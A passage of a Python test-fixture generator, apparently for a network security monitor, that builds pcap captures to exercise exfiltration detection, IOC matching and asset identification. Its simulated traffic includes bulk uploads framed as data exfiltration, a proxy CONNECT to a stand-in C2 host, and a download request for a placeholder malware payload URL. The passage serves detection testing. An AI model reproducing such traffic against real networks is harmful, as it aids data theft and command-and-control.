        t = s.server_send(b"HTTP/1.1 200 Connection established\r\n\r\n", t + 0.01)
    t = s.client_send(client_hello(sni or target), t + 0.01)
    t = s.server_send(server_hello(), t + 0.02)
    t = s.client_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.client_send(tls_record(23, rand_bytes(200)), t + 0.01)
    if upload:
        t = s.client_send(tls_record(23, rand_bytes(200)), t + 1, skip=upload)
    t = s.server_send(tls_record(23, rand_bytes(100)), t + 0.01)
    return s.close(t + 0.01)


def proxy_probe(cap, src, dst, dport, req, status, t, upload=0):
    """HTTP 요청 한 줄과 응답(상태 지정). upload 가 있으면 같은 연결로 그만큼 더 보낸다."""
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.client_send(req, t)
    t = s.server_send(("HTTP/1.1 %s\r\nContent-Length: 0\r\n\r\n" % status).encode(), t + 0.01)
    if upload:
        t = s.client_send(rand_bytes(300), t + 0.5, skip=upload)
    return s.close(t + 0.01)


def gen_exfil_proxy(out):
    """명시적 프록시(10.0.40.5:3128, 내부 대역) 경유 업로드와 클라우드 서비스 1시간 누적(12).
    .10 Dropbox 로 30MB 두 번(10분 간격): 12 탐지(합계 60MB), 10·14 미탐(연결마다·1분마다 30MB).
    .11 S3 로 60MB 한 번: 10·12·14 탐지. .12 일반 사이트로 60MB: 10·14 탐지, 12 미탐(클라우드 아님).
    .13 Dropbox 로 20MB 두 번: 미탐(합계 40MB). .14 프록시 없이 Dropbox 로 20MB 세 번(10분 간격): 12 탐지(합계 60MB).
    .15 배운 프록시로 첫 요청 없이 60MB: 10·14 탐지(프록시 경유), 12 미탐(목적지 이름 모름).
    .16 내부 일반 서버(10.0.40.6:8080, 프록시 아님)로 60MB: 미탐.
    프록시 자신이 외부로 60MB(Dropbox): 미탐(같은 전송을 PC 쪽에서 봄).
    프록시가 아닌 곳을 배우지 않는지: 10.0.41.x(아래 주석)."""
    mb = 1024 * 1024
    P = "10.0.40.5"
    cap = Capture()
    t = T0 + 1
    proxy_upload(cap, "10.0.40.10", P, t, "uploads.dropboxapi.com", upload=30 * mb)
    proxy_upload(cap, "10.0.40.10", P, t + 600, "content.dropboxapi.com", upload=30 * mb)
    proxy_upload(cap, "10.0.40.11", P, t + 30, "nsm-test.s3.ap-northeast-2.amazonaws.com", upload=60 * mb)
    proxy_upload(cap, "10.0.40.12", P, t + 60, "www.example.com", upload=60 * mb)
    proxy_upload(cap, "10.0.40.13", P, t + 90, "uploads.dropboxapi.com", upload=20 * mb)
    proxy_upload(cap, "10.0.40.13", P, t + 700, "uploads.dropboxapi.com", upload=20 * mb)
    for i in range(3):
        tls_session(cap, "10.0.40.14", "93.184.215.70", t + 120 + 600 * i, sni="uploads.dropboxapi.com",
                    upload_skip=20 * mb)
    proxy_upload(cap, "10.0.40.15", P, t + 150, "unknown.example", upload=60 * mb, connect=False)
    bulk_upload(cap, "10.0.40.16", "10.0.40.6", 8080, 60 * mb, t + 180)
    tls_session(cap, P, "93.184.215.71", t + 210, sni="uploads.dropboxapi.com", upload_skip=60 * mb)
    # 프록시가 아닌 곳은 배우지 않는다(10.0.41.x)
    #   외부 스캐너의 CONNECT(405) 를 받은 내부 웹서버 .31 이 외부로 60MB: 10·14 탐지(출발지 제외 안 됨)
    #   내부 PC .32 -> 그 웹서버 .31:80 으로 60MB: 미탐(내부 전송)
    #   외부 스캐너의 절대 URL GET(200) 을 받은 .33 이 외부로 60MB: 10·14 탐지
    #   내부 PC .34 -> 내부 서버 .35:8080 CONNECT 거부(405) 뒤 같은 연결로 60MB: 미탐
    #   내부 PC .36 한 대만 CONNECT 에 성공한 디버깅 프록시 .37:8888 이 외부로 60MB: 10·14 탐지(PC 3대 미만)
    scan = "198.51.100.9"
    t2 = t + 240
    t2 = proxy_probe(cap, scan, "10.0.41.31", 80, b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n",
                     "405 Method Not Allowed", t2)
    t2 = bulk_upload(cap, "10.0.41.31", "93.184.215.80", 443, 60 * mb, t2 + 70)
    t2 = proxy_probe(cap, "10.0.41.32", "10.0.41.31", 80,
                     b"POST /upload HTTP/1.1\r\nHost: intranet\r\nContent-Length: 62914560\r\n\r\n", "100 Continue", t2 + 70,
                     upload=60 * mb)
    t2 = proxy_probe(cap, scan, "10.0.41.33", 80, b"GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\n\r\n",
                     "200 OK", t2 + 70)
    t2 = bulk_upload(cap, "10.0.41.33", "93.184.215.81", 443, 60 * mb, t2 + 70)
    t2 = proxy_probe(cap, "10.0.41.34", "10.0.41.35", 8080,
                     b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n", "405 Method Not Allowed", t2 + 70,
                     upload=60 * mb)
    t2 = proxy_upload(cap, "10.0.41.36", "10.0.41.37", t2 + 70, "www.example.com", upload=1 * mb, pport=8888)
    t2 = tls_session(cap, "10.0.41.37", "93.184.215.82", t2 + 70, sni="www.example.com", upload_skip=60 * mb)
    cap.tick(t + 1800)
    cap.write(os.path.join(out, "exfil_proxy.pcap"))


# --------------------------------------------------------------------------- 35 IOC 일치(IP·도메인·URL)

def gen_ioc(out):
    """IOC 파일(btest 안 ioc.tsv): IP 93.184.216.66, 대역 93.184.217.0/24, 도메인 evil-ioc.example·phish-ioc.example,
    URL http://dl.malware-ioc.example/payload/a.exe, 만료된 도메인 old-ioc.example, 예외용 IP 93.184.216.67.
    .10 IOC IP 로 TCP 연결 성립(탐지, established) / .11 IOC IP 로 SYN 만(탐지, attempt) / .12 IOC 대역 93.184.217.77(탐지)
    .13 DNS x1.cdn.evil-ioc.example(하위 도메인, 탐지, lookup) / .14 DNS evil-ioc.example.safe.example(접미사 아님, 미탐)
    .15 TLS SNI login.phish-ioc.example(탐지) / .16 HTTP dl.malware-ioc.example/payload/a.exe?x=1(쿼리 뗀 URL, 탐지)
    .17 같은 호스트의 다른 경로(미탐) / IOC IP -> .18:22 들어온 연결(기본 미탐, ioc_match_inbound=T 면 탐지)
    .19 만료된 old-ioc.example 조회(미탐) / .20 예외(drop) 걸린 93.184.216.67 연결 / 리졸버 10.0.0.53 이 대신 묻는 조회(미탐)
    .22 일반 통신(미탐) / .23 프록시 10.0.42.5:3128 로 CONNECT c2.evil-ioc.example:443(탐지, http_host)"""
    cap = Capture()
    t = T0 + 1
    t = tcp_established(cap, "10.0.42.10", "93.184.216.66", 443, t)
    s = Tcp(cap, "10.0.42.11", "93.184.216.66", 8443)
    s._c("S", t + 1)
    s._c("S", t + 2)
    t = tcp_established(cap, "10.0.42.12", "93.184.217.77", 8080, t + 3)
    dns_exchange(cap, "10.0.42.13", "x1.cdn.evil-ioc.example", 0, t + 1, answer="93.184.215.91")
    dns_exchange(cap, "10.0.42.14", "evil-ioc.example.safe.example", 0, t + 2, answer="93.184.215.92")
    t = tls_session(cap, "10.0.42.15", "93.184.215.93", t + 3, sni="login.phish-ioc.example")
    t = http_exchange(cap, "10.0.42.16", "93.184.215.94", "GET", "/payload/a.exe?x=1", t + 1, host="dl.malware-ioc.example")
    t = http_exchange(cap, "10.0.42.17", "93.184.215.94", "GET", "/other.html", t + 1, host="dl.malware-ioc.example")
    t = tcp_established(cap, "93.184.216.66", "10.0.42.18", 22, t + 1)
    dns_exchange(cap, "10.0.42.19", "old-ioc.example", 0, t + 1, answer="93.184.215.95")
    t = tcp_established(cap, "10.0.42.20", "93.184.216.67", 443, t + 2)
    q = cap.l3(DNS_SERVER, "8.8.8.8") / UDP(sport=RNG.randint(20000, 60000), dport=53) / DNS(
        id=RNG.randint(1, 65535), rd=1, qd=DNSQR(qname="www.evil-ioc.example"))
    cap.add(q, t + 1)
    t = tls_session(cap, "10.0.42.22", "93.184.215.96", t + 2, sni="www.example.com")
    s = Tcp(cap, "10.0.42.23", "10.0.42.5", 3128)
    t = s.handshake(t + 1)
    t = s.client_send(b"CONNECT c2.evil-ioc.example:443 HTTP/1.1\r\nHost: c2.evil-ioc.example:443\r\n\r\n", t)
    t = s.server_send(b"HTTP/1.1 200 Connection established\r\n\r\n", t + 0.01)
    t = s.client_send(client_hello("c2.evil-ioc.example"), t + 0.01)
    t = s.server_send(server_hello(), t + 0.02)
    t = s.close(t + 0.01)
    cap.tick(t + 120)
    cap.write(os.path.join(out, "ioc.pcap"))


# --------------------------------------------------------------------------- 프록시 학습: CONNECT 2xx 뒤 TLS 가 있어야 배움

def gen_proxy_learn(out):
    """어떤 요청에도 200 으로 답하는 내부 장비(.20:8080, 프린터·NAS 류)를 점검 장비 .10 이 CONNECT 로 두드림(TLS 없음):
    프록시로 배우지 않아야 한다 -> PC .30 이 그 장비로 60MB 올려도 유출 미탐.
    진짜 프록시 .5:3128 은 PC .31 의 CONNECT 200 뒤 TLS 가 이어져 배움 -> .31 이 첫 요청 없이 60MB 올리면 10·14 탐지.
    처음 보는 프록시 .22:8080 에 PC .32 가 CONNECT 200 + TLS 뒤 같은 연결로 60MB -> 10·14 탐지(터널 확인 뒤부터 셈)."""
    mb = 1024 * 1024
    cap = Capture()
    t = T0 + 1
    t = proxy_probe(cap, "10.0.43.10", "10.0.43.20", 8080,
                    b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n", "200 OK", t)
    t = proxy_probe(cap, "10.0.43.10", "10.0.43.21", 8080,
                    b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n", "200 OK", t + 1)
    t = bulk_upload(cap, "10.0.43.30", "10.0.43.20", 8080, 60 * mb, t + 70)
    t = proxy_upload(cap, "10.0.43.31", "10.0.43.5", t + 70, "www.example.com")
    t = proxy_upload(cap, "10.0.43.31", "10.0.43.5", t + 70, "unknown.example", upload=60 * mb, connect=False)
    t = proxy_upload(cap, "10.0.43.32", "10.0.43.22", t + 70, "files.example.net", upload=60 * mb, pport=8080)
    cap.tick(t + 120)
    cap.write(os.path.join(out, "proxy_learn.pcap"))


# --------------------------------------------------------------------------- 자산 식별: 라우팅 구간에서도 보이는 신호

def smb2_krb_session_setup(realm, svc, host):
    """SMB2 SESSION_SETUP 요청(NetBIOS 머리 포함). 보안 버퍼는 SPNEGO 안의 Kerberos AP-REQ(서비스 티켓)."""
    from scapy.all import ASN1_BIT_STRING, ASN1_GENERAL_STRING, ASN1_STRING, raw
    from scapy.layers.gssapi import GSSAPI_BLOB
    from scapy.layers.kerberos import (KRB_AP_REQ, KRB_GSSAPI_Token, KRB_InnerToken, KRB_Ticket,
                                       EncryptedData, PrincipalName)
    from scapy.layers.spnego import SPNEGO_MechType, SPNEGO_negToken, SPNEGO_negTokenInit, SPNEGO_Token
    ticket = KRB_Ticket(realm=ASN1_GENERAL_STRING(realm),
                        sname=PrincipalName(nameType=2, nameString=[ASN1_GENERAL_STRING(p) for p in [svc] + host.split("/")]),
                        encPart=EncryptedData(etype=18, kvno=3, cipher=ASN1_STRING(rand_bytes(64))))
    # ap-options 는 실제 클라이언트처럼 32비트(mutual-required)로 넣는다(비우면 Zeek 가 해석하지 못함).
    ap = KRB_AP_REQ(apOptions=ASN1_BIT_STRING("00100000" + "0" * 24), ticket=ticket, authenticator=EncryptedData(etype=18, cipher=ASN1_STRING(rand_bytes(48))))
    blob = raw(GSSAPI_BLOB(innerToken=SPNEGO_negToken(token=SPNEGO_negTokenInit(
        mechTypes=[SPNEGO_MechType(oid="1.2.840.48018.1.2.2"), SPNEGO_MechType(oid="1.2.840.113554.1.2.2")],
        mechToken=SPNEGO_Token(value=KRB_GSSAPI_Token(innerToken=KRB_InnerToken(root=ap)))))))
    hdr = b"\xfeSMB" + struct.pack("<HHIHHIIQIIQ16s", 64, 0, 0, 1, 1, 0, 0, 2, 0xfeff, 0, 0, b"\x00" * 16)
    body = struct.pack("<HBBIIHHQ", 25, 0, 1, 1, 0, 64 + 24, len(blob), 0) + blob
    msg = hdr + body
    return b"\x00" + len(msg).to_bytes(3, "big") + msg


def gen_asset_krb_spn(out):
    """자산 식별 Kerberos 서비스 이름(10.0.54.x, realm AD.EXAMPLE.ORG). PC 가 서버 445 로 SMB2 SESSION_SETUP(AP-REQ):
    .10 은 cifs/FS01.ad.example.org -> 서버 이름·도메인, .11 은 도메인 이름 자체(cifs/ad.example.org, DFS 루트) -> 기록 안 함,
    .12 는 짧은 이름(cifs/FS03) -> 이름만, .13 은 MSSQLSvc/db01.ad.example.org:1433 -> 포트를 뗀 이름,
    외부 93.184.216.50 은 자산 대역이 아니라 기록 안 함."""
    cap = Capture()
    t = T0 + 1
    for cli, srv, svc, host in [("10.0.54.100", "10.0.54.10", "cifs", "FS01.ad.example.org"),
                                ("10.0.54.101", "10.0.54.11", "cifs", "ad.example.org"),
                                ("10.0.54.102", "10.0.54.12", "cifs", "FS03"),
                                ("10.0.54.103", "10.0.54.13", "MSSQLSvc", "db01.ad.example.org:1433"),
                                ("10.0.54.104", "93.184.216.50", "cifs", "files.example.net")]:
        s = Tcp(cap, cli, srv, 445)
        t = s.handshake(t + 1)
        t = s.client_send(smb2_krb_session_setup("AD.EXAMPLE.ORG", svc, host), t)
        t = s.close(t + 0.05)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "asset_krb_spn.pcap"))


def http_server_reply(cap, cli, srv, dport, req, server, t):
    s = Tcp(cap, cli, srv, dport)
    t = s.handshake(t)
    t = s.client_send(req, t)
    t = s.server_send(("HTTP/1.1 200 OK\r\nServer: %s\r\nContent-Length: 2\r\n\r\nok" % server).encode(), t + 0.01)
    return s.close(t + 0.01)


def gen_asset_http_server(out):
    """자산 식별 HTTP Server 헤더(10.0.53.x). PC .100 이 내부 서버에 요청:
    .10 IIS 10.0(-> windows server 2016+), .11 Apache Ubuntu(-> linux(ubuntu)), .12 WinRM 5985 HTTPAPI(-> windows),
    .14 nginx(OS 없음, 소프트웨어만). 프록시 .5:3128 에 절대 URL 로 보낸 요청의 응답(외부 사이트 Server)은 .5 에 붙이지 않음.
    외부 93.184.216.34 응답은 자산 대역이 아니라 기록 안 함."""
    cap = Capture()
    t = T0 + 1
    get = b"GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    for srv, port, host, server in [("10.0.53.10", 80, "intranet", "Microsoft-IIS/10.0"),
                                    ("10.0.53.11", 80, "wiki", "Apache/2.4.52 (Ubuntu)"),
                                    ("10.0.53.12", 5985, "app01:5985", "Microsoft-HTTPAPI/2.0"),
                                    ("10.0.53.14", 8080, "jenkins:8080", "nginx/1.24.0"),
                                    ("93.184.216.34", 80, "www.example.com", "ECS (sec/96EC)")]:
        t = http_server_reply(cap, "10.0.53.100", srv, port, get % host.encode(), server, t + 1)
    t = http_server_reply(cap, "10.0.53.100", "10.0.53.5", 3128,
                          b"GET http://www.example.com/ HTTP/1.1\r\nHost: www.example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
                          "Microsoft-IIS/8.5", t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "asset_http_server.pcap"))


def gen_dhcp_relay(out):
    """자산 식별 DHCP 릴레이: 단말 L2 구간이 아니라 릴레이(라우터 10.0.52.1) -> DHCP 서버(10.0.51.67) 구간만 보이는 경우.
    67/udp <-> 67/udp 로 DISCOVER/OFFER/REQUEST/ACK 가 오가고 giaddr 가 10.0.52.1. 단말(pc-relay01) 은 ACK 에서 10.0.52.20 할당."""
    from scapy.layers.dhcp import BOOTP, DHCP
    cap = Capture()
    t = T0 + 1
    relay, server, cli_ip = "10.0.52.1", "10.0.51.67", "10.0.52.20"
    mac = bytes.fromhex("3c5282aa0052")
    cid = b"\x01" + mac
    prl = [1, 3, 6, 15, 31, 33, 43, 44, 46, 47, 119, 121, 249, 252]
    xid = 0x5a5a0052

    def pkt(src, dst, op, mtype, opts, yiaddr="0.0.0.0"):
        return cap.l3(src, dst) / UDP(sport=67, dport=67) / BOOTP(
            op=op, hops=1 if op == 1 else 0, xid=xid, yiaddr=yiaddr, giaddr=relay, chaddr=mac + b"\x00" * 10) / \
            DHCP(options=[("message-type", mtype)] + opts + ["end"])

    req_opts = [("client_id", cid), ("hostname", b"pc-relay01"), ("vendor_class_id", b"MSFT 5.0"),
                ("param_req_list", prl)]
    srv_opts = [("server_id", server), ("lease_time", 86400), ("subnet_mask", "255.255.255.0"),
                ("router", relay), ("domain", b"corp.example")]
    cap.add(pkt(relay, server, 1, "discover", req_opts), t)
    cap.add(pkt(server, relay, 2, "offer", srv_opts, yiaddr=cli_ip), t + 0.01)
    cap.add(pkt(relay, server, 1, "request", [("requested_addr", cli_ip), ("server_id", server)] + req_opts), t + 0.02)
    cap.add(pkt(server, relay, 2, "ack", srv_opts, yiaddr=cli_ip), t + 0.03)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "dhcp_relay.pcap"))


def gen_agent_policy(out):
    """자산 식별 고객 정의 에이전트 정책(10.0.55.x). 테스트의 정책 파일과 짝:
    ep-mgr(서버 .5 + 8443): .10 연결 성립 -> 맞음, .11 다른 서버 .6 -> 아님, .12 거부된 연결 -> 아님.
    nac(서버 없이 7001·7002, 2개 이상): .13 두 포트 -> 맞음, .14 한 포트 -> 아님.
    edr-cloud(도메인 sensor.edr-vendor.example): .15 SNI 하위 도메인 -> 맞음, .16 프록시 .4:3128 CONNECT -> 맞음,
    .17 제조사 웹사이트 www.edr-vendor.example -> 아님.
    patch(User-Agent "PatchAgent/"): .18 -> 맞음, .19 브라우저 -> 아님."""
    cap = Capture()
    t = T0 + 1
    t = tcp_established(cap, "10.0.55.10", "10.0.55.5", 8443, t)
    t = tcp_established(cap, "10.0.55.11", "10.0.55.6", 8443, t + 1)
    t = Tcp(cap, "10.0.55.12", "10.0.55.5", 8443).rejected(t + 1)
    t = tcp_established(cap, "10.0.55.13", "10.0.55.7", 7001, t + 1)
    t = tcp_established(cap, "10.0.55.13", "10.0.55.7", 7002, t + 1)
    t = tcp_established(cap, "10.0.55.14", "10.0.55.7", 7001, t + 1)
    for cli, sni in [("10.0.55.15", "ts01.sensor.edr-vendor.example"), ("10.0.55.17", "www.edr-vendor.example")]:
        s = Tcp(cap, cli, "93.184.216.80", 443)
        t = s.handshake(t + 1)
        t = s.client_send(client_hello(sni), t)
        t = s.server_send(server_hello(), t + 0.02)
        t = s.close(t + 0.01)
    t = proxy_upload(cap, "10.0.55.16", "10.0.55.4", t + 1, "ts02.sensor.edr-vendor.example")
    for cli, ua in [("10.0.55.18", "PatchAgent/3.2 (Windows)"), ("10.0.55.19", "Mozilla/5.0 (Windows NT 10.0)")]:
        req = ("GET /update/check HTTP/1.1\r\nHost: patch.corp.example\r\nUser-Agent: %s\r\n\r\n" % ua).encode()
        t = http_server_reply(cap, cli, "10.0.55.8", 80, req, "Microsoft-IIS/10.0", t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "agent_policy.pcap"))


def device_cert_der(attrs):
    """결정적인 자체서명 인증서, 주체·발급자에 여러 속성(장비 인증서 모사). attrs = [(OID 이름, 값), ...]"""
    from cryptography import x509
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.hazmat.primitives import serialization
    from cryptography.x509.oid import NameOID

    key = Ed25519PrivateKey.from_private_bytes(bytes(range(2, 34)))
    name = x509.Name([x509.NameAttribute(getattr(NameOID, k), v) for k, v in attrs])
    cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key())
            .serial_number(20261120)
            .not_valid_before(dt.datetime(2026, 1, 1, tzinfo=dt.timezone.utc))
            .not_valid_after(dt.datetime(2027, 1, 1, tzinfo=dt.timezone.utc))
            .sign(key, None))
    return cert.public_bytes(serialization.Encoding.DER)


def fp_handshake(cap, s, t, syn, synack):
    """옵션·TTL·윈도를 지정한 3-way handshake. syn/synack = (ttl, window, tcp options, df)."""
    for who, (ttl, win, opts, df) in (("c", syn), ("s", synack)):
        src, dst = (s.cli, s.srv) if who == "c" else (s.srv, s.cli)
        ip = IP(src=src, dst=dst, ttl=ttl, flags="DF" if df else 0)
        if who == "c":
            tcp = TCP(sport=s.sport, dport=s.dport, flags="S", seq=s.cseq, window=win, options=opts)
        else:
            tcp = TCP(sport=s.dport, dport=s.sport, flags="SA", seq=s.sseq, ack=s.cseq + 1, window=win, options=opts)
        cap.add(Ether(src=mac_of(src), dst=mac_of(dst)) / ip / tcp, t)
        t += 0.001
    s.cseq += 1
    s.sseq += 1
    s._c("A", t)
    return t + 0.001


def gen_asset_fingerprint(out):
    """자산 식별 지문 입력(10.0.56.x). SNMP 응답: 스위치 .20(sysDescr·sysObjectID·sysName), 프린터 .21(sysDescr).
    TCP SYN 지문: Windows 클라이언트 .30(ittl 128), Linux 서버 .31(SYN-ACK ittl 64, TS), macOS 클라이언트 .32(win 65535 ws 6),
    Windows 서버 .33(SYN-ACK ittl 128), 네트워크 장비 .20(SYN-ACK ittl 255). 배너·헤더: .31 SSH OpenSSH Ubuntu, .33 IIS 10.0,
    NAS .34 장비 인증서(O=Example NAS Corp, OU=NAS). 스위치·프린터는 제조사 OUI 가 있는 MAC(전역 관리 주소)."""
    from scapy.layers.snmp import SNMP, SNMPget, SNMPresponse, SNMPvarbind
    from scapy.asn1.asn1 import ASN1_OID, ASN1_STRING, ASN1_NULL
    cap = Capture()
    t = T0 + 1
    macs = {"10.0.56.20": "00:1b:54:12:34:20", "10.0.56.21": "3c:2a:f4:12:34:21"}
    oids = ["1.3.6.1.2.1.1.1.0", "1.3.6.1.2.1.1.2.0", "1.3.6.1.2.1.1.5.0"]
    for dev, vals in [("10.0.56.20", [ASN1_STRING(b"Example IOS Software, C2960 Software, Version 15.0(2)SE11, RELEASE SOFTWARE (fc3)\r\nTechnical Support: http://www.example.com/techsupport"),
                                      ASN1_OID("1.3.6.1.4.1.9.1.1208"), ASN1_STRING(b"core-sw01.corp.example")]),
                      ("10.0.56.21", [ASN1_STRING(b"EXAMPLE ETHERNET MULTI-ENVIRONMENT,ROM none,JETDIRECT,JD153"), None, None])]:
        rid = RNG.randint(1, 30000)
        req = SNMP(community="public", PDU=SNMPget(id=rid, varbindlist=[SNMPvarbind(oid=ASN1_OID(o), value=ASN1_NULL(0)) for o in oids]))
        rsp = SNMP(community="public", PDU=SNMPresponse(id=rid, varbindlist=[SNMPvarbind(oid=ASN1_OID(o), value=v) for o, v in zip(oids, vals) if v is not None]))
        cap.add(Ether(src=mac_of("10.0.56.2"), dst=macs[dev]) / IP(src="10.0.56.2", dst=dev) / UDP(sport=50161, dport=161) / req, t)
        cap.add(Ether(src=macs[dev], dst=mac_of("10.0.56.2")) / IP(src=dev, dst="10.0.56.2") / UDP(sport=161, dport=50161) / rsp, t + 0.01)
        t += 1
    WIN = (128, 64240, [("MSS", 1460), ("NOP", None), ("WScale", 8), ("NOP", None), ("NOP", None), ("SAckOK", b"")], True)
    MAC_OS = (64, 65535, [("MSS", 1460), ("NOP", None), ("WScale", 6), ("NOP", None), ("NOP", None), ("Timestamp", (1, 0)), ("SAckOK", b""), ("EOL", None)], True)
    LINUX_SA = (64, 65160, [("MSS", 1460), ("SAckOK", b""), ("Timestamp", (2, 1)), ("NOP", None), ("WScale", 7)], True)
    WINSRV_SA = (128, 65535, [("MSS", 1460), ("NOP", None), ("WScale", 8), ("SAckOK", b"")], True)
    NET_SA = (255, 4128, [("MSS", 536)], False)
    # Windows 클라이언트 -> Linux SSH 서버
    s = Tcp(cap, "10.0.56.30", "10.0.56.31", 22)
    t = fp_handshake(cap, s, t, WIN, LINUX_SA)
    t = s.server_send(b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6\r\n", t + 0.01)
    t = s.client_send(b"SSH-2.0-PuTTY_Release_0.78\r\n", t + 0.01)
    t = s.close(t + 0.05)
    # macOS 클라이언트 -> Windows IIS 서버
    s = Tcp(cap, "10.0.56.32", "10.0.56.33", 80)
    t = fp_handshake(cap, s, t + 1, MAC_OS, WINSRV_SA)
    t = s.client_send(b"GET / HTTP/1.1\r\nHost: intranet\r\nUser-Agent: Mozilla/5.0 (Macintosh)\r\n\r\n", t)
    t = s.server_send(b"HTTP/1.1 200 OK\r\nServer: Microsoft-IIS/10.0\r\nContent-Length: 2\r\n\r\nok", t + 0.01)
    t = s.close(t + 0.01)
    # 관리 서버 -> 스위치(SSH 응답만)
    s = Tcp(cap, "10.0.56.2", "10.0.56.20", 22)
    t = fp_handshake(cap, s, t + 1, LINUX_SA[:1] + (64240,) + LINUX_SA[2:], NET_SA)
    t = s.close(t + 0.01)
    # NAS 장비 인증서
    cert = device_cert_der([("COMMON_NAME", "nas01.corp.example"), ("ORGANIZATIONAL_UNIT_NAME", "NAS"),
                            ("ORGANIZATION_NAME", "Example NAS Corp"), ("COUNTRY_NAME", "TW")])
    s = Tcp(cap, "10.0.56.30", "10.0.56.34", 5001)
    t = s.handshake(t + 1)
    t = s.client_send(client_hello("nas01.corp.example"), t)
    t = s.server_send(server_hello(cert), t + 0.02)
    t = s.close(t + 0.05)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "asset_fingerprint.pcap"))


def tcp_dialog(cap, cli, srv, dport, t, steps):
    """steps: [("s"|"c", bytes), ...] 순서대로 주고받는 TCP 대화."""
    s = Tcp(cap, cli, srv, dport)
    t = s.handshake(t)
    for who, data in steps:
        t = (s.server_send if who == "s" else s.client_send)(data, t + 0.01)
    return s.close(t + 0.01)


def gen_asset_banners(out):
    """자산 식별 서비스 배너(10.0.57.x, 클라이언트 .100). 남김: .10 HTTP 401 Basic realm, .12 Digest realm(nonce 는 뺌),
    .20 SIP User-Agent(전화기)·.21 Server(PBX), .30 FTP 220, .31 SMTP 220(STARTTLS 의 220 은 아님), .32 POP3 +OK, .33 MySQL 8.0.36.
    안 남김: .11 Negotiate·NTLM 토큰, 프록시 .5:3128 경유 응답의 realm."""
    cap = Capture()
    t = T0 + 1
    C = "10.0.57.100"
    get = b"GET /admin HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    r401 = "HTTP/1.1 401 Unauthorized\r\n%sContent-Length: 0\r\n\r\n"
    for srv, port, req, hdr in [
            ("10.0.57.10", 80, get % b"router", 'WWW-Authenticate: Basic realm="Example Router"\r\n'),
            ("10.0.57.11", 80, get % b"intranet", "WWW-Authenticate: Negotiate\r\nWWW-Authenticate: NTLM TlRMTVNTUAACAAAADAAMADgAAAA=\r\n"),
            ("10.0.57.12", 80, get % b"cam", 'WWW-Authenticate: Digest realm="Example Cam", qop="auth", nonce="5f1e2d3c4b5a6978"\r\n'),
            ("10.0.57.5", 3128, b"GET http://www.example.com/ HTTP/1.1\r\nHost: www.example.com\r\n\r\n", 'WWW-Authenticate: Basic realm="External Site"\r\n')]:
        t = tcp_dialog(cap, C, srv, port, t + 1, [("c", req), ("s", (r401 % hdr).encode())])
    sip_req = ("REGISTER sip:pbx.corp.example SIP/2.0\r\nVia: SIP/2.0/UDP 10.0.57.20:5060;branch=z9hG4bK77a1\r\n"
               "From: <sip:1001@pbx.corp.example>;tag=a1\r\nTo: <sip:1001@pbx.corp.example>\r\nCall-ID: 77a1@10.0.57.20\r\n"
               "CSeq: 1 REGISTER\r\nContact: <sip:1001@10.0.57.20>\r\nUser-Agent: Example IP Phone 7841/12.8.1\r\nContent-Length: 0\r\n\r\n")
    sip_rsp = ("SIP/2.0 200 OK\r\nVia: SIP/2.0/UDP 10.0.57.20:5060;branch=z9hG4bK77a1\r\nFrom: <sip:1001@pbx.corp.example>;tag=a1\r\n"
               "To: <sip:1001@pbx.corp.example>;tag=b2\r\nCall-ID: 77a1@10.0.57.20\r\nCSeq: 1 REGISTER\r\nServer: Example PBX 16.0\r\nContent-Length: 0\r\n\r\n")
    cap.add(cap.l3("10.0.57.20", "10.0.57.21") / UDP(sport=5060, dport=5060) / Raw(sip_req.encode()), t + 1)
    cap.add(cap.l3("10.0.57.21", "10.0.57.20") / UDP(sport=5060, dport=5060) / Raw(sip_rsp.encode()), t + 1.01)
    t += 2
    t = tcp_dialog(cap, C, "10.0.57.30", 21, t + 1, [("s", b"220 nas01 Example FTP Service (Version 3.0).\r\n"), ("c", b"USER anonymous\r\n"),
                                                    ("s", b"331 Password required\r\n"), ("c", b"QUIT\r\n"), ("s", b"221 Goodbye\r\n")])
    t = tcp_dialog(cap, C, "10.0.57.31", 25, t + 1, [("s", b"220 mail.corp.example ESMTP ExampleMail 9.1 ready\r\n"), ("c", b"EHLO pc\r\n"),
                                                    ("s", b"250-mail.corp.example\r\n250 STARTTLS\r\n"), ("c", b"STARTTLS\r\n"),
                                                    ("s", b"220 2.0.0 Ready to start TLS\r\n")])
    t = tcp_dialog(cap, C, "10.0.57.32", 110, t + 1, [("s", b"+OK Example POP3 server v2.3 ready\r\n"), ("c", b"CAPA\r\n"),
                                                     ("s", b"+OK Capability list follows\r\nUSER\r\n.\r\n"), ("c", b"QUIT\r\n"), ("s", b"+OK bye\r\n")])
    hs = (b"\x0a" + b"8.0.36\x00" + struct.pack("<I", 9) + b"abcdefgh\x00" + struct.pack("<H", 0xffff) + b"\x21"
          + struct.pack("<H", 2) + struct.pack("<H", 0xc3ff) + bytes([21]) + b"\x00" * 10 + b"ijklmnopqrst\x00" + b"mysql_native_password\x00")
    t = tcp_dialog(cap, C, "10.0.57.33", 3306, t + 1, [("s", len(hs).to_bytes(3, "little") + b"\x00" + hs)])
    cap.tick(t + 60)
    cap.write(os.path.join(out, "asset_banners.pcap"))


def dhcp_ack_relay(cap, relay, server, cli_ip, mac, hostname, vendor, t):
    """릴레이 구간 DHCP REQUEST/ACK 한 쌍(호스트 이름·vendor class)."""
    from scapy.layers.dhcp import BOOTP, DHCP
